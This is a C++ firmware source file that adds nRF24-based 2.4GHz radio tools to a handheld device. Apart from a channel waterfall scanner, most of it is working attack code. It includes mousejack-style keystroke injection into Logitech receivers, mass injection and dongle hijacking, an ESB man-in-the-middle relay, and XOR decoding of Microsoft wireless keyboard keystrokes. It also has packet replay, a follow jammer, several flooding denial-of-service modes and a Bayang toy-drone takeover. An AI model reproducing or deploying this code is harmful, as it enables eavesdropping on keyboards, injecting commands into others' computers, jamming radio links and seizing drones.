// fx_nrf.cpp — extra 2.4GHz / nRF24 features (DEMRCAN2), native style.
// Grouped under one submenu entry ("NRF Extra") -> native selector:
//   1 Waterfall        2 KeySniffer
//   3 Unifying Inject  4 Drone Takeover (Bayang)
// Reuses RF24 + the project's NRF SPI pins. Needs an nRF24 module connected.
// KeySniffer / Unifying / Drone are experimental and need on-air tuning.
// Authorised use only.

#include "config.h"
#include "icon.h"
#include "shared.h"
#include "fxui.h"

#define C_BG   BLACK
#define C_TXT  UI_TEXT
#define C_GRN  GREEN
#define C_ORA  ORANGE
#define C_RED  RED
#define C_GRY  GRAY

namespace {

RF24 fxradio(CE_PIN_1, CSN_PIN_1, 16000000);

void nrfBus() { SPI.begin(NRF24_SPI_SCK, NRF24_SPI_MISO, NRF24_SPI_MOSI, NRF24_SPI_SS); }
bool nrfBegin() {
  nrfBus();
  bool ok = fxradio.begin();
  // SPI/wiring sanity: begin() can return true on some cores even with a dead
  // module, so confirm the chip answers before trusting it.
  if (ok && !fxradio.isChipConnected()) ok = false;
  fxradio.setAutoAck(false);
  fxradio.stopListening();
  fxradio.setPALevel(RF24_PA_MAX, true);
  fxradio.setDataRate(RF24_2MBPS);
  fxradio.setRetries(0, 0);
  // register read-back: write a channel and read it back; a mismatch means the
  // SPI link is bad (MISO stuck, wrong CSN, no power) — report absent, don't hang.
  if (ok) { fxradio.setChannel(76); if (fxradio.getChannel() != 76) ok = false; }
  return ok;
}
void toHex(const uint8_t* b, int n, char* out) {
  const char* h = "0123456789ABCDEF";
  int j = 0;
  for (int i = 0; i < n && j < 46; i++) { out[j++] = h[b[i] >> 4]; out[j++] = h[b[i] & 0xF]; }
  out[j] = 0;
}
// build a 40-bit pipe address from 5 bytes (avoids reading past a 5-byte array)
uint64_t addr5(const uint8_t* a) {
  uint64_t v = 0;
  for (int i = 0; i < 5; i++) v |= (uint64_t)a[i] << (8 * i);
  return v;
}

// ───────────────────────── 1. Waterfall (channel scanner) ─────────────────────────
namespace WF {
bool frame = false, ok = false;
const int TOP = 60;
int  act[64];
void setup() { ok = nrfBegin(); frame = false; }
void loop() {
  if (!frame) {
    Fx::header("2.4GHz Waterfall", false, C_GRN);
    if (!ok) Fx::leftText("nRF24 not found", 120, C_RED);
    Fx::nav("Back", nullptr, "Exit", nullptr, nullptr);
    fxWaterfallReset();
    frame = true;
  }
  if (!ok) return;
  for (int b = 0; b < 63; b++) {
    int hits = 0;
    for (int s = 0; s < 4; s++) {
      fxradio.setChannel(b * 2);
      fxradio.startListening();
      delayMicroseconds(130);
      fxradio.stopListening();
      if (fxradio.testCarrier()) hits++;
    }
    act[b] = hits;
  }
  fxWaterfallLine(act, 63, 0, 4, TOP, Fx::bottom() - TOP);
}
}  // namespace WF

// ───────────────────────── 2. KeySniffer (promiscuous dump) ─────────────────────────
namespace KS {
bool frame = false, ok = false;
uint8_t ch = 2;
uint32_t lastHop = 0;
void promisc() {
  fxradio.setAutoAck(false);
  fxradio.disableCRC();
  fxradio.setAddressWidth(2);
  fxradio.setPayloadSize(32);
  fxradio.openReadingPipe(0, 0x0055AALL);     // common wireless-HID preamble marker
  fxradio.setDataRate(RF24_2MBPS);
  fxradio.setChannel(ch);
  fxradio.startListening();
}
void setup() { ok = nrfBegin(); ch = 2; lastHop = 0; frame = false; if (ok) promisc(); }
void loop() {
  if (!frame) {
    Fx::header("KeySniffer", false, C_GRN);
    Fx::leftText(ok ? "hop + dump 2.4GHz frames" : "nRF24 not found", 56, ok ? C_GRY : C_RED);
    Fx::termReset(72);
    Fx::nav("Back", nullptr, "Exit", nullptr, nullptr);
    frame = true;
  }
  if (!ok) return;
  if (millis() - lastHop > 120) {              // hop channels
    ch += 3; if (ch > 83) ch = 2;
    fxradio.setChannel(ch);
    lastHop = millis();
  }
  if (fxradio.available()) {
    uint8_t buf[32];
    fxradio.read(buf, 32);
    char hx[48]; toHex(buf, 8, hx);
    char l[64]; snprintf(l, sizeof(l), "ch%02d %s", ch, hx);
    Fx::termLine(l, C_GRN);
  }
}
}  // namespace KS

// ───────────────────────── 3. Unifying Inject (experimental) ─────────────────────────
// Logitech Unifying keystroke injection is address-specific. This scans for an
// active address, then sends a demo HID frame. Needs the real dongle address +
// tuning to actually inject; structure is here to build on.
namespace UNI {
bool frame = false, ok = false, haveAddr = false, running = false;
uint8_t addr[5] = {0, 0, 0, 0, 0};
uint8_t ch = 5;
uint32_t lastTx = 0;
// Unifying HID frame: [dev][0xC1][mod][0][key]...[checksum]
void buildKey(uint8_t* f, uint8_t key) {
  memset(f, 0, 10);
  f[0] = 0x00; f[1] = 0xC1; f[2] = 0x00; f[3] = 0x00; f[4] = key;
  uint8_t cs = 0; for (int i = 0; i < 9; i++) cs += f[i]; f[9] = -cs;
}
void scanForAddr() {
  Fx::termLine("[*] scanning for device...", C_TXT);
  fxradio.setAutoAck(false); fxradio.disableCRC(); fxradio.setAddressWidth(5);
  fxradio.setPayloadSize(32); fxradio.setDataRate(RF24_2MBPS);
  for (int c = 2; c <= 83 && !haveAddr; c += 1) {
    fxradio.setChannel(c);
    fxradio.openReadingPipe(0, 0xAALL);
    fxradio.startListening();
    uint32_t t0 = millis();
    while (millis() - t0 < 25) {
      if (fxradio.available()) {
        uint8_t b[32]; fxradio.read(b, 32);
        memcpy(addr, b, 5); ch = c; haveAddr = true;
        char l[40]; char hx[16]; toHex(addr, 5, hx);
        snprintf(l, sizeof(l), "[+] ch%d addr %s", c, hx);
        Fx::termLine(l, C_GRN);
        break;
      }
    }
    fxradio.stopListening();
    if (featureExitButtonPressed()) break;
  }
  if (!haveAddr) Fx::termLine("[-] none found", C_RED);
}
void setup() { ok = nrfBegin(); haveAddr = false; running = false; frame = false; }
void loop() {
  if (!frame) {
    Fx::header("Unifying Inject", false, C_ORA);
    Fx::leftText(ok ? "R=scan, then R=inject" : "nRF24 not found", 56, ok ? C_GRY : C_RED);
    Fx::termReset(72);
    Fx::termLine("[!] experimental", C_ORA);
    Fx::nav("Back", nullptr, "Exit", nullptr, "Go");
    frame = true;
  }
  if (!ok) return;
  if (running) {
    if (millis() - lastTx > 50) {
      uint8_t f[10]; buildKey(f, 0x04 + (millis() / 200) % 26);  // cycle a..z
      fxradio.stopListening();
      fxradio.openWritingPipe(addr5(addr));
      fxradio.setChannel(ch);
      fxradio.write(f, 10);
      char l[32]; snprintf(l, sizeof(l), "[>] key frame sent");
      Fx::termLine(l, C_TXT);
      lastTx = millis();
    }
    return;
  }
  if (isButtonPressedEdge(BTN_RIGHT)) {
    if (!haveAddr) { scanForAddr(); frame = false; }
    else { running = true; lastTx = 0; Fx::termLine("[>] injecting...", C_ORA); }
  }
}
}  // namespace UNI

// ───────────────────────── 4. Drone Takeover (Bayang) ─────────────────────────
// Bayang protocol bind + throttle. Experimental: many toy drones use Bayang on
// 2.4GHz. Needs tuning per model. Authorised / your own drone only.
namespace DR {
bool frame = false, ok = false, running = false;
uint8_t txid[4] = {0xA5, 0x00, 0x00, 0x00};
const uint8_t bayangChans[4] = {0, 34, 68, 0};   // hop set (0 recomputed from bind)
uint8_t chIdx = 0, throttle = 0;
uint32_t lastTx = 0;
void buildBayang(uint8_t* p, uint8_t thr) {
  memset(p, 0, 15);
  p[0] = 0xA5;                 // data flag
  p[1] = 0xFA;
  p[2] = 0x00;                 // flags
  p[3] = 0x00;
  p[4] = 0x00;                 // aileron hi
  p[5] = 0x00;
  p[6] = (uint8_t)(thr >> 0);  // throttle
  p[7] = 0x00;
  p[8] = txid[0]; p[9] = txid[1]; p[10] = txid[2];
  uint8_t sum = 0; for (int i = 0; i < 14; i++) sum += p[i];
  p[14] = sum;
}
void radioCfg() {
  fxradio.setAutoAck(false);
  fxradio.setAddressWidth(5);
  fxradio.setPayloadSize(15);
  fxradio.setDataRate(RF24_1MBPS);
  const uint8_t a[5] = {0x4B, 0x59, 0x03, 0xA5, 0x00};        // common Bayang bind addr
  fxradio.openWritingPipe(addr5(a));
  fxradio.stopListening();
}
void setup() { ok = nrfBegin(); running = false; frame = false; throttle = 0; chIdx = 0; }
void loop() {
  if (!frame) {
    Fx::header("Drone Takeover", false, C_ORA);
    Fx::leftText(ok ? "Bayang  R=arm/throttle+" : "nRF24 not found", 56, ok ? C_GRY : C_RED);
    Fx::termReset(72);
    Fx::termLine("[!] experimental / your drone", C_ORA);
    Fx::nav("Back", "Thr-", "Exit", "Thr+", "Arm");
    frame = true;
    if (ok) radioCfg();
  }
  if (!ok) return;
  if (isButtonPressedEdge(BTN_UP))   { if (throttle < 250) throttle += 10; }
  if (isButtonPressedEdge(BTN_DOWN)) { if (throttle > 0) throttle -= 10; }
  if (isButtonPressedEdge(BTN_RIGHT)) { running = !running; Fx::termLine(running ? "[>] armed" : "[*] disarmed", running ? C_GRN : C_GRY); }
  if (running && millis() - lastTx > 5) {
    uint8_t p[15]; buildBayang(p, throttle);
    fxradio.setChannel(bayangChans[chIdx & 3] ? bayangChans[chIdx & 3] : 0);
    fxradio.write(p, 15);
    chIdx++;
    lastTx = millis();
    static uint32_t ld = 0;
    if (millis() - ld > 300) { char l[32]; snprintf(l, sizeof(l), "[>] thr %u tx", throttle); Fx::termLine(l, C_TXT); ld = millis(); }
  }
}
}  // namespace DR


// ========== page 2/3 attack features (DEMRCAN2) ==========
// nRF24 required; untestable without the module. Inject/MITM/decode are
// experimental first-cut (like UNI/DR) and need on-air tuning. Authorised use only.
uint8_t  s_atkCh = 2;
uint32_t s_atkCnt = 0, s_atkUi = 0;

// ── shared boxed-panel chrome for every nRF attack/analysis screen ──
// Draws a "Status" panel (Ch / Pkts+rate / Mode) and an "Activity" log panel so the
// features look like the reference UI instead of a flat terminal. atkCount() refreshes
// the live Ch/Pkts/rate; tunable screens also get Ch-/Ch+/Hop on the nav bar.
int busiestCh();   // defined just below
const char* s_atkSub = "";
uint32_t s_atkRateT = 0, s_atkRateN = 0, s_atkRate = 0;
bool     s_atkTunable = false;
int      s_atkTermTop = 124;

void atkStatusRows() {
  char v[30];
  snprintf(v, sizeof(v), "%d   2.%03d GHz", (int)s_atkCh, 400 + (int)s_atkCh);
  Fx::kv("Ch", v, 70, C_GRY, C_GRN);
  snprintf(v, sizeof(v), "%lu   %lu/s", (unsigned long)s_atkCnt, (unsigned long)s_atkRate);
  Fx::kv("Pkts", v, 84, C_GRY, C_GRN);
  Fx::kv("Mode", s_atkSub[0] ? s_atkSub : "-", 98, C_GRY, C_ORA);
}

void atkFrame(const char* t, const char* sub, bool tunable = false) {
  Fx::header(t, false, C_GRN);
  s_atkSub = (sub ? sub : "");
  s_atkTunable = tunable;
  s_atkRateT = millis(); s_atkRateN = s_atkCnt; s_atkRate = 0;
  Fx::panel("Status", 4, 58, 232, 54, C_GRY);
  atkStatusRows();
  int top = 122;
  Fx::panel("Activity", 4, top, 232, Fx::bottom() - top - 4, C_GRY);
  s_atkTermTop = top + 12;
  Fx::termReset(s_atkTermTop);
  if (tunable) Fx::nav("Back", "Ch-", "Exit", "Ch+", "Hop");
  else         Fx::nav("Back", nullptr, "Exit", nullptr, nullptr);
}

// Call in loop() on tunable screens: UP=Ch+, DOWN=Ch-, RIGHT=Hop to busiest channel.
void atkButtons() {
  if (!s_atkTunable) return;
  bool ch = false;
  if (isButtonPressedEdge(BTN_UP))    { if (s_atkCh < 125) s_atkCh++; ch = true; }
  if (isButtonPressedEdge(BTN_DOWN))  { if (s_atkCh > 0)   s_atkCh--; ch = true; }
  if (isButtonPressedEdge(BTN_RIGHT)) { s_atkCh = (uint8_t)busiestCh(); ch = true; }
  if (ch) { fxradio.setChannel(s_atkCh); atkStatusRows(); }
}
int busiestCh() {
  int best = 2, bh = -1;
  for (int c = 2; c <= 82; c++) {
    fxradio.setChannel(c); fxradio.startListening(); delayMicroseconds(140);
    int h = 0; for (int k = 0; k < 16; k++) if (fxradio.testCarrier()) h++;
    fxradio.stopListening(); if (h > bh) { bh = h; best = c; }
  }
  return best;
}
void logiKey(uint8_t mod, uint8_t key, uint8_t* f) {   // 10-byte Logitech unencrypted keystroke
  memset(f, 0, 10); f[1] = 0xC1; f[3] = mod; f[5] = key;
  uint8_t s = 0; for (int i = 0; i < 9; i++) s += f[i]; f[9] = (uint8_t)(256 - s);
}
void atkCount(const char* fmt, uint16_t col) {
  uint32_t now = millis();
  if (now - s_atkRateT >= 1000) {                 // refresh live Ch/Pkts/rate once a second
    s_atkRate = (s_atkCnt - s_atkRateN) * 1000UL / (now - s_atkRateT);
    s_atkRateN = s_atkCnt; s_atkRateT = now;
    atkStatusRows();
  }
  if (now - s_atkUi > 300) { char l[36]; snprintf(l, sizeof(l), fmt, (unsigned long)s_atkCnt); Fx::termLine(l, col); s_atkUi = now; }
}

// 1. Promiscuous Sniffer
namespace PROMISC { bool fr; uint8_t ch; uint32_t hop;
void setup(){ nrfBegin(); fxradio.setAutoAck(false); fxradio.disableCRC(); fxradio.setAddressWidth(2); fxradio.setPayloadSize(32); fxradio.openReadingPipe(0,0x00AALL); fxradio.setDataRate(RF24_2MBPS); ch=2; fxradio.setChannel(ch); fxradio.startListening(); fr=false; hop=0; }
void loop(){ if(!fr){ atkFrame("Promiscuous Sniffer","raw 2.4GHz capture"); fr=true; }
  if(millis()-hop>50){ ch++; if(ch>80)ch=2; fxradio.setChannel(ch); hop=millis(); }
  if(fxradio.available()){ uint8_t b[32]; fxradio.read(b,32); char hx[40]; toHex(b,8,hx); char l[56]; snprintf(l,sizeof(l),"c%02u %s",ch,hx); Fx::termLine(l,C_GRN); } }
}
// 2. Ping Flood
namespace PINGF { bool fr;
void setup(){ nrfBegin(); fxradio.setChannel(s_atkCh); fxradio.openWritingPipe(0xE7E7E7E7E7LL); fr=false; s_atkCnt=0; s_atkUi=0; }
void loop(){ if(!fr){ atkFrame("Ping Flood","DoS target address",true); fr=true; }
  atkButtons();
  uint8_t p[32]; memset(p,0x55,32); fxradio.writeFast(p,32); s_atkCnt++; atkCount("[>] ping x%lu",C_RED); }
}
// 3. Protocol Fuzzer
namespace FUZZ { bool fr;
void setup(){ nrfBegin(); fxradio.setChannel(s_atkCh); fxradio.openWritingPipe(0xA0A0A0A0A0LL); fr=false; s_atkCnt=0; s_atkUi=0; }
void loop(){ if(!fr){ atkFrame("Protocol Fuzzer","malformed ESB",true); fr=true; }
  atkButtons();
  uint8_t p[32]; int n=1+(int)random(32); for(int i=0;i<n;i++) p[i]=(uint8_t)random(256); fxradio.setPayloadSize(n); fxradio.writeFast(p,n); s_atkCnt++; atkCount("[>] fuzz x%lu",C_ORA); }
}
// ---- promiscuous target discovery (Bastille/mousejack technique) ----
// Scans channels in 2-byte promiscuous mode, collects 5-byte candidate addresses
// and locks onto one seen repeatedly. Real discovery instead of blind sweeping.
// Validate a promiscuous capture as a real ESB packet via its CRC16 (poly 0x1021,
// init 0xFFFF over address+PCF+payload). Only small payloads fit the 32-byte buffer.
bool esbValid(const uint8_t* p) {
  int pl = p[5] >> 2;
  if (pl < 1 || pl > 24) return false;
  int dataBits = 40 + 9 + pl * 8;      // 5-byte addr + 9-bit PCF + payload
  if (dataBits + 16 > 256) return false;
  uint16_t crc = 0xFFFF;
  for (int i = 0; i < dataBits; i++) {
    int bit = (p[i >> 3] >> (7 - (i & 7))) & 1;
    bool c15 = (crc >> 15) & 1;
    crc <<= 1;
    if (c15 ^ bit) crc ^= 0x1021;
  }
  uint16_t rx = 0;
  for (int i = 0; i < 16; i++) { int idx = dataBits + i; rx = (rx << 1) | ((p[idx >> 3] >> (7 - (idx & 7))) & 1); }
  return crc == rx;
}
bool nrfDiscover(uint8_t* addr, uint8_t& chOut, uint32_t timeoutMs) {
  fxradio.setAutoAck(false); fxradio.disableCRC();
  fxradio.setAddressWidth(2); fxradio.setPayloadSize(32);
  fxradio.openReadingPipe(0, 0x00AALL); fxradio.setDataRate(RF24_2MBPS);
  uint8_t cand[8][5]; uint8_t hits[8]; int nc = 0;
  uint8_t ch = 2; fxradio.setChannel(ch); fxradio.startListening();
  uint32_t t0 = millis(), hop = millis();
  while (millis() - t0 < timeoutMs) {
    if (featureExitButtonPressed()) break;
    if (millis() - hop > 40) { ch++; if (ch > 80) ch = 2; fxradio.setChannel(ch); hop = millis(); }
    if (fxradio.available()) {
      uint8_t b[32]; fxradio.read(b, 32);
      if (esbValid(b)) { memcpy(addr, b, 5); chOut = ch; fxradio.stopListening(); return true; }  // CRC-valid: real device
      bool allsame = true; for (int i = 1; i < 5; i++) if (b[i] != b[0]) allsame = false;
      if (allsame) continue;                                  // reject obvious noise
      int f = -1; for (int i = 0; i < nc; i++) if (memcmp(cand[i], b, 5) == 0) { f = i; break; }
      if (f >= 0) { if (++hits[f] >= 2) { memcpy(addr, b, 5); chOut = ch; fxradio.stopListening(); return true; } }
      else if (nc < 8) { memcpy(cand[nc], b, 5); hits[nc] = 1; nc++; }
    }
  }
  fxradio.stopListening();
  if (nc > 0) { memcpy(addr, cand[0], 5); chOut = ch; return true; }   // best candidate
  return false;
}

// 4. Mass Mousejack Inject (discovers targets, injects benign keystrokes to all)
namespace MASSINJ { bool fr; int phase; uint8_t addrs[6][5]; int na, ti; uint8_t ch;
void setup(){ nrfBegin(); fr=false; phase=0; na=0; ti=0; s_atkCnt=0; s_atkUi=0; }
void loop(){
  if(!fr){ atkFrame("Mass Mousejack","finding targets"); fr=true; }
  if(phase==0){
    uint8_t a[5], c;
    if(nrfDiscover(a,c,1200)){
      bool dup=false; for(int i=0;i<na;i++) if(memcmp(addrs[i],a,5)==0) dup=true;
      if(!dup && na<6){ memcpy(addrs[na],a,5); ch=c; na++; char hx[16]; toHex(a,5,hx); char l[40]; snprintf(l,sizeof(l),"[+] tgt %s",hx); Fx::termLine(l,C_GRN); }
    }
    if(na>=3){ phase=1; Fx::termLine("[>] injecting all...",C_RED); nrfBegin(); fxradio.setChannel(ch); }
  } else {
    if(na==0){ Fx::termLine("[-] no targets",C_RED); phase=0; return; }
    fxradio.openWritingPipe(addr5(addrs[ti]));
    uint8_t f[10]; logiKey(0,0x04,f); fxradio.writeFast(f,10); logiKey(0,0,f); fxradio.writeFast(f,10);
    ti=(ti+1)%na; s_atkCnt++; atkCount("[>] inject %lu",C_RED);
  }
}
}
// 5. Dongle Hijack (locks one target, continuous inject)
namespace HIJACK { bool fr, locked; uint8_t addr[5], ch;
void setup(){ nrfBegin(); fr=false; locked=false; s_atkCnt=0; s_atkUi=0; }
void loop(){
  if(!fr){ atkFrame("Dongle Hijack","locking target..."); fr=true; }
  if(!locked){
    if(nrfDiscover(addr,ch,1500)){ locked=true; char hx[16]; toHex(addr,5,hx); char l[40]; snprintf(l,sizeof(l),"[+] locked %s c%u",hx,ch); Fx::termLine(l,C_GRN); nrfBegin(); fxradio.setChannel(ch); fxradio.openWritingPipe(addr5(addr)); }
    else Fx::termLine("[*] scanning...",C_GRY);
    return;
  }
  uint8_t f[10]; logiKey(0,0x28,f); fxradio.writeFast(f,10); logiKey(0,0,f); fxradio.writeFast(f,10); s_atkCnt++; atkCount("[>] hijack tx %lu",C_RED);
}
}
// 6. ESB MITM (locks link, captures + relays)
namespace MITMF { bool fr, locked; uint8_t addr[5], ch;
void setup(){ nrfBegin(); fr=false; locked=false; s_atkCnt=0; }
void loop(){
  if(!fr){ atkFrame("ESB MITM","locking link..."); fr=true; }
  if(!locked){
    if(nrfDiscover(addr,ch,1500)){ locked=true; char hx[16]; toHex(addr,5,hx); char l[40]; snprintf(l,sizeof(l),"[+] link %s c%u",hx,ch); Fx::termLine(l,C_GRN); fxradio.setAutoAck(false); fxradio.setAddressWidth(5); fxradio.openReadingPipe(0,addr5(addr)); fxradio.setChannel(ch); fxradio.startListening(); }
    return;
  }
  if(fxradio.available()){ uint8_t b[32]; fxradio.read(b,32); fxradio.stopListening(); fxradio.openWritingPipe(addr5(addr)); fxradio.writeFast(b,32); fxradio.startListening(); s_atkCnt++; char hx[24]; toHex(b,6,hx); char l[40]; snprintf(l,sizeof(l),"[relay] %s",hx); Fx::termLine(l,C_ORA); }
}
}
// 7. Keyboard Full Decode (Microsoft XOR decryption)
namespace KBDEC { bool fr; uint8_t ch; uint32_t hop;
void setup(){ nrfBegin(); fxradio.setAutoAck(false); fxradio.disableCRC(); fxradio.setAddressWidth(2); fxradio.setPayloadSize(32); fxradio.openReadingPipe(0,0x00AALL); ch=2; fxradio.setChannel(ch); fxradio.startListening(); fr=false; hop=0; }
void loop(){
  if(!fr){ atkFrame("Keyboard Decode","MS wireless kbd (XOR)"); fr=true; }
  if(millis()-hop>50){ ch++; if(ch>80)ch=2; fxradio.setChannel(ch); hop=millis(); }
  if(fxradio.available()){ uint8_t b[32]; fxradio.read(b,32);
    static const char* HIDL="  abcdefghijklmnopqrstuvwxyz1234567890\n\x1b\b\t -=[]\\#;'`,./";
    // MS 2.4GHz keyboards XOR the HID report with the device address (cycled).
    uint8_t dec[16]; for(int i=0;i<16;i++) dec[i]=b[9+i]^b[i%5];
    uint8_t usage=dec[2]; bool shift=(dec[0]&0x22);
    if(usage>=4 && usage-4<(int)strlen(HIDL)){ char c=HIDL[usage-4]; if(shift && c>='a'&&c<='z') c-=32; char l[10]={'[',c,']',0}; Fx::termLine(l,C_GRN); } }
}
}
// 8. Rolling Replay (locks target, captures 8, replays)
namespace ROLLR { bool fr, locked, cap; uint8_t addr[5], ch, buf[8][32]; int n;
void setup(){ nrfBegin(); fr=false; locked=false; cap=true; n=0; }
void loop(){
  if(!fr){ atkFrame("Rolling Replay","lock, capture 8, replay"); fr=true; }
  if(!locked){
    if(nrfDiscover(addr,ch,1500)){ locked=true; fxradio.setAutoAck(false); fxradio.setAddressWidth(5); fxradio.openReadingPipe(0,addr5(addr)); fxradio.setChannel(ch); fxradio.startListening(); char l[24]; snprintf(l,sizeof(l),"[+] locked c%u",ch); Fx::termLine(l,C_GRN); }
    return;
  }
  if(cap){ if(fxradio.available() && n<8){ fxradio.read(buf[n],32); n++; char l[20]; snprintf(l,sizeof(l),"[cap %d/8]",n); Fx::termLine(l,C_GRN); if(n>=8){ cap=false; fxradio.stopListening(); fxradio.openWritingPipe(addr5(addr)); Fx::termLine("[>] replaying loop",C_ORA);} } }
  else { for(int i=0;i<n;i++){ fxradio.writeFast(buf[i],32); delay(4);} delay(150); }
}
}

// 9. Follow Jammer
namespace FOLLOWJ { bool fr; uint32_t rescan; uint8_t ch;
void setup(){ nrfBegin(); ch=busiestCh(); fxradio.startConstCarrier(RF24_PA_MAX,ch); fr=false; rescan=millis(); }
void loop(){ if(!fr){ atkFrame("Follow Jammer","jam active ch"); char l[20]; snprintf(l,sizeof(l),"[>] jam ch %u",ch); Fx::termLine(l,C_RED); fr=true; }
  if(millis()-rescan>1500){ fxradio.stopConstCarrier(); int nc=busiestCh(); if(nc!=ch){ ch=nc; char l[20]; snprintf(l,sizeof(l),"[>] -> ch %u",ch); Fx::termLine(l,C_RED);} fxradio.startConstCarrier(RF24_PA_MAX,ch); rescan=millis(); } }
}
// 10. ACK Flood
namespace ACKF { bool fr;
void setup(){ nrfBegin(); fxradio.setAutoAck(true); s_atkCh=(uint8_t)busiestCh(); fxradio.setChannel(s_atkCh); fxradio.openWritingPipe(0xE7E7E7E7E7LL); fxradio.setRetries(0,0); fr=false; s_atkCnt=0; s_atkUi=0; }
void loop(){ if(!fr){ atkFrame("ACK Flood","auto-ack storm",true); fr=true; }
  atkButtons();
  uint8_t p[8]; memset(p,0xAA,8); fxradio.writeFast(p,8); s_atkCnt++; atkCount("[>] ack x%lu",C_ORA); }
}
// 11. Collision Flood
namespace COLL { bool fr;
void setup(){ nrfBegin(); fxradio.setAutoAck(false); fxradio.setChannel(s_atkCh); fxradio.openWritingPipe((uint64_t)0x0000000000ULL); fr=false; s_atkCnt=0; s_atkUi=0; }
void loop(){ if(!fr){ atkFrame("Collision Flood","force collisions",true); fr=true; }
  atkButtons();
  uint8_t p[32]; memset(p,0xFF,32); for(int i=0;i<8;i++) fxradio.writeFast(p,32); s_atkCnt+=8; atkCount("[>] coll x%lu",C_RED); }
}
// 12. Retransmit Storm
namespace RETX { bool fr;
void setup(){ nrfBegin(); fxradio.setAutoAck(true); fxradio.setRetries(15,15); s_atkCh=(uint8_t)busiestCh(); fxradio.setChannel(s_atkCh); fxradio.openWritingPipe(0xDEADBEEF00LL); fr=false; s_atkCnt=0; s_atkUi=0; }
void loop(){ if(!fr){ atkFrame("Retransmit Storm","retransmit abuse",true); fr=true; }
  atkButtons();
  uint8_t p[16]; memset(p,0x5A,16); fxradio.write(p,16); s_atkCnt++; atkCount("[>] retx x%lu",C_ORA); }
}


inline bool fxLeave() { return isButtonPressedEdge(BTN_LEFT) || featureExitButtonPressed(); }

void nrfRelease() {
  fxradio.stopListening();
  fxradio.powerDown();
  SPI.begin(SD_SCLK, SD_MISO, SD_MOSI, SD_CS);   // hand the shared SPI back to SD/display
}

}  // anonymous namespace

// ═══════════════════════ public feature wrappers ═══════════════════════
// Each 2.4GHz tool is now its own submenu entry, launched via runFxFeature().
// The wrapper adapts the inner tool (setup/loop) to the setup/loop/exit contract
// and handles BTN_LEFT / Exit. The radio is released on exit.

#define FX_WRAP_NRF(PUB, INNER)                                             \
  namespace PUB {                                                           \
    void setup() { feature_exit_requested = false;                         \
                   setTouchButtonInputEnabled(true); INNER::setup(); }      \
    void loop()  { maintainTouchNavBar(); INNER::loop();                   \
                   if (fxLeave()) feature_exit_requested = true; delay(6); }\
    void exit()  { nrfRelease(); }                                          \
  }

FX_WRAP_NRF(FxNrfWF,  WF)
FX_WRAP_NRF(FxNrfKS,  KS)
FX_WRAP_NRF(FxNrfUNI, UNI)
FX_WRAP_NRF(FxNrfDR,  DR)

FX_WRAP_NRF(FxNrfPromisc, PROMISC)
FX_WRAP_NRF(FxNrfPingF,   PINGF)
FX_WRAP_NRF(FxNrfFuzz,    FUZZ)
FX_WRAP_NRF(FxNrfMassInj, MASSINJ)
FX_WRAP_NRF(FxNrfHijack,  HIJACK)
FX_WRAP_NRF(FxNrfMitm,    MITMF)
FX_WRAP_NRF(FxNrfKbDec,   KBDEC)
FX_WRAP_NRF(FxNrfRoll,    ROLLR)
FX_WRAP_NRF(FxNrfFollowJ, FOLLOWJ)
FX_WRAP_NRF(FxNrfAckF,    ACKF)
FX_WRAP_NRF(FxNrfColl,    COLL)
FX_WRAP_NRF(FxNrfRetx,    RETX)

